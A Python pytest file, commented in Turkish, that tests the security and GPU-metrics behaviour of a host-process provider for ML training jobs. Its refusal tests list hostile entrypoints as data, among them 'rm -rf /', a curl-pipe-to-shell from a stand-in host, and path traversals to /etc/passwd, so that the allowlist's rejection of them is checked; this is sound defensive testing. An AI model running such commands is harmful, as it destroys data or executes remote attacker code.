"""`local-process` saglayicisi guvenlik testleri (Bolum 0.2 / 13.1).

Bu saglayici konteyner izolasyonunu birakir (Apple Silicon'da GPU'ya baska
turlu erisilemez), bu yuzden allowlist kontrolu TEK savunma hattidir.
Sozlesmenin degismeyen kurali: hicbir endpoint, hicbir kosulda kullanicidan
gelen dizeyi komut olarak yurutmez.
"""

from __future__ import annotations

import asyncio
import sys
import tempfile
import uuid
from pathlib import Path

import pytest
from app.compute.local_process import (
    _TEMPLATE_DIRECTORIES,
    LocalProcessProvider,
    _resolve_entrypoint,
    _training_root,
)
from app.templates.base import all_templates


def make_spec(template_key: str, entrypoint: str):  # type: ignore[no-untyped-def]
    from app.compute.base import RunSpec, S3Credentials

    return RunSpec(
        job_id=uuid.uuid4(),
        run_id=uuid.uuid4(),
        template_key=template_key,
        image_ref="akort/training-llm-sft-lora:1",
        entrypoint=entrypoint,
        config={},
        workspace_path=str(Path(tempfile.gettempdir()) / "mtp-test-workspace"),
        job_token="test-token",
        # Varsayilan `scoped` kipte saglayici kimliksiz spec'i reddeder.
        s3_credentials=S3Credentials(
            access_key_id="GECICIANAHTAR",
            secret_access_key="gecici-sir-degeri-123",
            session_token="gecici-oturum-anahtari-456",
        ),
    )


def test_every_template_maps_to_a_real_script() -> None:
    """Allowlist ile registry ayrisamaz: her sablonun betigi diskte olmalidir."""
    root = _training_root()
    for spec in all_templates():
        directory = _TEMPLATE_DIRECTORIES.get(spec.key)
        assert directory is not None, f"{spec.key} icin dizin eslemesi yok"
        script = Path(spec.entrypoint.split()[-1]).name
        assert (root / directory / script).is_file(), f"{spec.key}: {directory}/{script} yok"


def test_registry_entrypoints_resolve(monkeypatch: pytest.MonkeyPatch) -> None:
    """TRAINING_PYTHON tanimli degilken worker'in kendi yorumlayicisi kullanilir.

    `settings` acikca sifirlanir: aksi halde test, gelistiricinin `.env`
    dosyasinda TRAINING_PYTHON tanimli olup olmamasina gore sonuc degistirir.
    """
    from app.core.config import settings

    monkeypatch.setattr(settings, "training_python", "")
    for spec in all_templates():
        command = _resolve_entrypoint(make_spec(spec.key, spec.entrypoint))
        assert command[0] == sys.executable
        assert command[1] == "-u"
        assert command[2].endswith(".py")


@pytest.mark.parametrize(
    "entrypoint",
    [
        "bash -c 'rm -rf /'",
        "sh /app/train.py",
        "/bin/sh -c python /app/train.py",
        "curl http://kotu.example/x | sh",
        "node /app/train.py",
    ],
)
def test_non_python_entrypoints_are_refused(entrypoint: str) -> None:
    with pytest.raises(PermissionError):
        _resolve_entrypoint(make_spec("llm-sft-lora", entrypoint))


@pytest.mark.parametrize(
    "script",
    [
        "/app/../../etc/passwd",
        "/etc/passwd",
        "../../../usr/bin/env",
        "/app/../train.py",
        "app/train.py",
    ],
)
def test_paths_outside_the_app_directory_are_refused(script: str) -> None:
    with pytest.raises(PermissionError):
        _resolve_entrypoint(make_spec("llm-sft-lora", f"python -u {script}"))


def test_unknown_template_key_is_refused() -> None:
    """Registry disinda bir anahtar, dizin eslemesi olmadigi icin reddedilir."""
    with pytest.raises(PermissionError):
        _resolve_entrypoint(make_spec("kullanici-uydurdu", "python -u /app/train.py"))


def test_missing_script_is_refused() -> None:
    with pytest.raises(FileNotFoundError):
        _resolve_entrypoint(make_spec("llm-sft-lora", "python -u /app/olmayan_betik.py"))


def test_script_stays_inside_the_training_tree() -> None:
    command = _resolve_entrypoint(make_spec("llm-sft-lora", "python -u /app/train.py"))
    resolved = Path(command[-1])
    assert _training_root().resolve() in resolved.parents


async def test_launch_refuses_to_run_inside_a_container(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Konteyner icinde MPS'e erisim yoktur; sessizce CPU'ya dusmek yerine hata."""
    monkeypatch.setattr("app.compute.local_process._in_container", lambda: True)
    provider = LocalProcessProvider()
    with pytest.raises(RuntimeError, match="worker-host"):
        await provider.launch(make_spec("llm-sft-lora", "python -u /app/train.py"))


@pytest.mark.parametrize(
    "gpus",
    [
        [],  # hic GPU bulunamadi
        [{"name": "Apple M4 Pro", "memory_total_mb": 49152}],  # kullanim bilinmiyor
        [{"name": "Bilinmeyen", "memory_used_mb": 100}],  # toplam bilinmiyor
    ],
)
async def test_gpu_sampling_reports_nothing_rather_than_inventing(
    monkeypatch: pytest.MonkeyPatch, gpus: list[dict[str, object]]
) -> None:
    """Olculemeyen VRAM icin sahte deger uretilmez (Bolum 0.2)."""
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(source=MetricsSource.HOST_AGENT, gpus=gpus)

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    assert await LocalProcessProvider().sample_gpu() is None


async def test_gpu_sampling_passes_measured_values_through(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(
            source=MetricsSource.HOST_AGENT,
            gpus=[
                {
                    "name": "NVIDIA GeForce RTX 4060",
                    "memory_total_mb": 8188,
                    "memory_used_mb": 6100,
                    "utilization_percent": 97.0,
                    "temperature_c": 71,
                }
            ],
        )

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    sample = await LocalProcessProvider().sample_gpu()
    assert sample is not None
    assert sample.vram_used_mb == 6100
    assert sample.vram_total_mb == 8188
    assert sample.utilization_percent == 97.0


async def test_unified_memory_reports_the_training_footprint_not_the_whole_machine(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Birlesik bellekte "GPU bellegi" tum sistemin RAM'i degildir.

    Gercek hata: Apple Silicon host ajani `memory_used_mb` olarak sistemin
    tamaminin kullandigi RAM'i bildiriyordu. Bu deger kosunun tepe VRAM'i
    olarak kaydedilince 8 GB butceyle planlanmis bir kosu 35 GB kullanmis
    gibi gorunuyordu. Olcum artik egitim process agacinin ayak izidir.
    """
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(
            source=MetricsSource.HOST_AGENT,
            gpus=[
                {
                    "name": "Apple M4 Pro",
                    "memory_total_mb": 36864,
                    "memory_used_mb": 35865,  # TUM makinenin kullandigi RAM
                    "utilization_percent": None,  # macOS olcmuyor
                    "unified_memory": True,
                }
            ],
        )

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    provider = LocalProcessProvider()
    monkeypatch.setattr(provider, "_training_footprint_mb", lambda: 3120)

    sample = await provider.sample_gpu()
    assert sample is not None
    assert sample.vram_used_mb == 3120, "sistem geneli degil, kosunun ayak izi"
    assert sample.vram_total_mb == 36864
    assert sample.utilization_percent is None, "olculmeyen yuzde sifir yazilmaz"


async def test_unified_memory_without_a_running_process_reports_nothing(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Olculecek process yoksa sistem RAM'ine geri DUSULMEZ."""
    from app.services.host_metrics import HostMetrics, MetricsSource

    async def fake_collect() -> HostMetrics:
        return HostMetrics(
            source=MetricsSource.HOST_AGENT,
            gpus=[
                {
                    "name": "Apple M4 Pro",
                    "memory_total_mb": 36864,
                    "memory_used_mb": 35865,
                    "unified_memory": True,
                }
            ],
        )

    monkeypatch.setattr("app.services.host_metrics.collect_host_metrics", fake_collect)
    assert await LocalProcessProvider().sample_gpu() is None


async def test_hf_home_is_not_inherited_from_the_container_path(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """`HF_HOME` konteyner yolundan miras alinmamali.

    Gercek hata: `.env` icinde `HF_HOME=/workspace/cache/hf` vardi ve
    `local-process` bunu host'a aktardi. Host'ta `/workspace` yok; model
    indirme `mkdir` ile dustu ve hata "bilinmeyen" olarak kaldi.
    """
    from app.compute import local_process
    from app.core.config import settings

    monkeypatch.setenv("HF_HOME", "/workspace/cache/hf")
    monkeypatch.setattr(settings, "host_workspace_root", str(tmp_path))

    captured: dict[str, str] = {}

    async def fake_exec(*args: object, **kwargs: object) -> object:
        captured.update(kwargs.get("env") or {})  # type: ignore[arg-type]

        class _Process:
            pid = 4242

            async def wait(self) -> int:
                return 0

        return _Process()

    monkeypatch.setattr("app.compute.local_process._in_container", lambda: False)
    monkeypatch.setattr("asyncio.create_subprocess_exec", fake_exec)

    provider = local_process.LocalProcessProvider()
    spec = make_spec("llm-sft-lora", "python -u /app/train.py")
    spec.workspace_path = str(tmp_path / "run")
    await provider.launch(spec)

    assert captured["HF_HOME"] != "/workspace/cache/hf"
    assert captured["HF_HOME"].startswith(str(tmp_path))
    # Onbellek calisma alani DISINDA: her kosu ayni modeli yeniden indirmemeli.
    assert "hf-cache" in captured["HF_HOME"]
    # Testte bloklayici cagri sorun degil, ama kural tum async
    # fonksiyonlara uygulanir; is parcacigina alinir.
    assert await asyncio.to_thread(Path(captured["HF_HOME"]).is_dir)


def test_container_worker_detects_that_the_provider_needs_the_host(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Yanlis kombinasyon ILK ISTEN ONCE soylenmeli.

    `COMPUTE_PROVIDER=local-process` + konteyner worker'i her job'i launch
    aninda dusurur. Uyari olmazsa kullanici egitimi kuyruga alip bekledikten
    sonra ogrenir.
    """
    from app.core.config import settings
    from app.workers import guards

    monkeypatch.setattr(settings, "compute_provider", "local-process")
    monkeypatch.setattr(guards.Path, "exists", lambda self: True)

    assert guards.host_provider_misconfigured()
    assert "make worker-host" in guards.HOST_PROVIDER_HINT, "uyari ne yapilacagini soylemeli"


@pytest.mark.parametrize(
    ("provider", "in_container"),
    [
        ("local-process", False),  # host worker: dogru kurulum
        ("local-docker", True),  # konteyner saglayici + konteyner worker
        ("mock", True),
    ],
)
def test_correct_setups_are_not_flagged(
    monkeypatch: pytest.MonkeyPatch,
    provider: str,
    in_container: bool,
) -> None:
    from app.core.config import settings
    from app.workers import guards

    monkeypatch.setattr(settings, "compute_provider", provider)
    monkeypatch.setattr(guards.Path, "exists", lambda self: in_container)

    assert not guards.host_provider_misconfigured()
